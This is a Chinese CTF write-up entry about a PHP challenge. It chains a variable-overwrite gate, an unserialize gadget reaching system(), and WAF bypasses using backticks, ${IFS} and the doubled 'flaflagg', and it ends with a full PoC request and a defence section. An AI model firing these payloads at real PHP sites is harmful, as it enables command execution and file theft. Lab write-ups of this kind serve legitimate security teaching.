---
id: ctf-web-php-varvar-parse-str-unserialize-destruct-call-user-func-echo-backtick-ifs-waf
title: PHP 反序列化 __destruct call_user_func_array 回调 echo→system 命令注入：黑名单只滤空格与 flag，用反引号 + ${IFS} + flaflagg 双写绕过；入口靠 $$key 变量变量 + parse_str 覆盖过闸
type: scenario
domain: ctf
path: ctf/web
technique: php-unserialize-destruct-call-user-func-echo-backtick-ifs-waf-bypass
tags:
- ctf
- web
- php
- deserialization
- call_user_func_array
- command-injection
- blacklist-bypass
- backtick
- parse-str
- variable-variable
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1402
  verified_at: '2026-12-20T02:51:28+08:00'
  notes: 已对照原文源码核对：19141key 变量变量 + parse_str 闸门、come 类 __wakeup/__destruct/waf/echo 源码、序列化 payload 与双写 flaflagg、反引号 + ${IFS} 绕过均与原文一致；verifier 将两处 .index.php.swp 修正为原文的 index.php.swp。
url: /docs/ctf/web/ctf-web-php-varvar-parse-str-unserialize-destruct-call-user-func-echo-backtick-ifs-waf/
draft: false
kb_aliases:
- 反引号 + ${IFS} 绕过命令黑名单
- flaflagg 双写绕过 flag 过滤
- $$key 变量变量 + parse_str 覆盖
- __destruct call_user_func_array 回调 echo
- system echo 反引号命令替换
- 私有属性 %00come%00method 序列化
- .swp 源码泄露后的 POP gadget
---

## 一句话结论

泄露的 PHP 源码用 `$$key = $value`（变量变量）+ `parse_str($_GET['a'])` 做闸门，过闸后 `unserialize($_POST['come'])`：`come` 类 `__destruct` 在 `method` 属于 `["echo"]` 时 `call_user_func_array([$this, $this->method], $this->args)`，而 `echo($host)` 是 `system("echo $host")`。`__wakeup` 里的 WAF 只删 `[<>*;|?\n ]` 和子串 `flag`，于是用反引号命令替换、`${IFS}` 代空格、`flaflagg` 双写成 `flag`，就能执行 `nl ../../../../flag` 读 flag。

## 原理

- **入口闸门**：
  ```php
  foreach($_GET as $key => $value) { if($i===1) { $i++; $$key = $value; } else break; }
  if($first==="doller") { @parse_str($_GET['a']); if($var==='give'){ if($bbb==='me'){ if($ccc==='flag'){ ... $come=@$_POST['come']; unserialize($come); }}}}
  ```
  第一个 GET 参数做 `$$key=$value` 生成同名变量；`parse_str($_GET['a'])` 把 `a` 里的 `var=give&bbb=me&ccc=flag` 展开成全局变量并覆盖默认值（PHP 5.x 下），故 `GET /?first=doller&a=var=give&bbb=me&ccc=flag` 一路通过到 `unserialize`。
- **POP gadget（`come` 类）**：
  ```php
  private $method; private $args;
  function __wakeup(){ foreach($this->args as $k => $v) $this->args[$k] = $this->waf(trim($v)); }
  function waf($str){ $str = preg_replace("/[<>*;|?\n ]/","",$str); $str = str_replace('flag','',$str); return $str; }
  function echo($host){ system("echo $host"); }
  function __destruct(){ if (in_array($this->method, array("echo"))) call_user_func_array(array($this, $this->method), $this->args); }
  ```
  `$method` 不受 `waf`/`trim` 处理，设成 `"echo"` 即过 `in_array`；`$args = ["host" => <命令串>]` 传给 `system("echo $host")`。私有属性在序列化串里名称为 `\0come\0method` / `\0come\0args`（表单里写作 `%00come%00method`、`%00come%00args`，长度 12 与 10）。
- **WAF 黑名单与绕过**：`preg_replace("/[<>*;|?\n ]/","",$str)` 去掉空格和 `<>*;|?\n`，`str_replace('flag','',$str)` 单次删子串 `flag`。但反引号 `` ` ``、`$`、`{`、`}`、`/`、`.` 均未过滤：
  - 反引号 `` `...` `` 在 shell 中做命令替换，输出被 `echo` 打印；
  - `${IFS}` 展开为空格，替代被过滤的空格（`nl${IFS}路径`）；
  - `flaflagg` 经单次 `str_replace('flag','')` 后恰剩 `flag`（`flflagag` 同理）。
- **`__wakeup` 时序**：`unserialize` 时 `__wakeup` 先跑，`flaflagg`→`flag` 在此发生，反引号与 `${IFS}` 原样保留；随后对象销毁触发 `__destruct`，执行 `system("echo `nl${IFS}../../../../flag`")`——shell 先跑 `nl ../../../../flag` 把 flag 文件内容作为参数回给 `echo`，输出进入 HTTP 响应。

## 触发条件

- 存在可控的反序列化入口（`unserialize($_POST['come'])`），本题入口前有 `$$key` + `parse_str` 变量覆盖型闸门；
- 代码中存在可回调任意方法（`call_user_func_array([$this, $this->method], …)`）或等价的 `__destruct`/`__wakeup` gadget，且最终落入 `system`/`echo` 拼接；
- WAF 用黑名单 `preg_replace` 且漏掉反引号、`$`、`{}`、`/`，对关键字 `flag` 只做一次 `str_replace`；
- 目标 flag 文件可用相对路径从当前工作目录到达（原文 `../../../../flag`）；
- 源码本身经 `index.php.swp` 泄露，可被 `vim -r` 还原。

## 利用步骤

1. 目录扫描/备份文件探测发现 `index.php.swp`，下载后用 `vim -r`（或 `strings`）还原源码（见 [[pentest-recon-vim-swap-file-source-recovery]]）。
2. 审计得到闸门与 `come` gadget；构造闸门 GET：`/?first=doller&a=var=give&bbb=me&ccc=flag`。
3. 构造序列化串（私有属性名长度 12/10，`%00` 为 NUL）：
   `O:4:"come":2:{s:12:"%00come%00method";s:4:"echo";s:10:"%00come%00args";a:1:{s:4:"host";s:30:"`nl${IFS}../../../../flaflagg`";}}`
4. 以表单 POST `come=<上述串>`。`__wakeup` 执行 waf：`flaflagg` 变 `flag`，反引号与 `${IFS}` 保留；`__destruct` 调 `echo($args['host'])` → `system("echo `nl${IFS}../../../../flag`")`。
5. 响应中即为 `nl` 输出的 flag 文件内容（`nl` 会把文件逐行编号打印）。

## PoC

```text
POST /?first=doller&a=var=give&bbb=me&ccc=flag HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

come=O:4:"come":2:{s:12:"%00come%00method";s:4:"echo";s:10:"%00come%00args";a:1:{s:4:"host";s:30:"`nl${IFS}../../../../flaflagg`";}}
```

（`host` 串长 30 = `` ` `` + `nl` + `${IFS}` + `../../../../` + `flaflagg` + `` ` ``；`%00` 经 PHP 表单解码为 NUL 构成私有属性名 `\0come\0method`。）

## 变体与关联

- **变体**：空格被过滤时可用 `${IFS}`、`$IFS$9`、`<`/`>`（本题 `<` 被滤则用 `${IFS}`）；换行/制表符；`flag` 单次替换可用 `flaflagg`/`flflagag`、`FLAG` 大小写（Linux 文件名大小写敏感则不行）、通配符 `fla?`、`fl*`（注意 `*` 被滤）；反引号被滤时可用 `$()` 或分号（本题 `;` 被滤）。
- **关联**：[[pentest-recon-vim-swap-file-source-recovery]]（.swp 源码恢复）、[[ctf-web-parse-str-varcov-md5-0e-loose-compare]]（parse_str 单参数变量覆盖）、[[ctf-web-extract-get-php-input-variable-variable-flag-read]]（变量变量读 flag）、[[ctf-web-php-double-eval-xor-backtick-command]]（PHP 反引号命令执行）。

## 检测与防御

- 不对外部输入调用 `unserialize`；必须用 `json_decode` 或 `unserialize($s, ['allowed_classes' => false])` 白名单。
- 禁止把用户可控的 `$method` 传给 `call_user_func_array`/可变方法调用，回调名应硬编码白名单映射。
- shell 调用用 `escapeshellarg`/参数数组形式；PHP 配置 `disable_functions` 禁用 `system`、`shell_exec`、`passthru`、反引号等，且不要在命令里拼接未过滤的变量。
- WAF 黑名单应覆盖反引号、`$`、`{}`、`()`、`/`、通配符等并递归/归一化处理；关键字过滤用大小写与去重归一化后再匹配，不要仅做一次 `str_replace`。
- `parse_str` 传入一维数组参数；代码中避免 `$$key`/`extract` 这类变量覆盖写法，或先 `unset($GLOBALS)` 并注册 `register_globals` 相关检查。
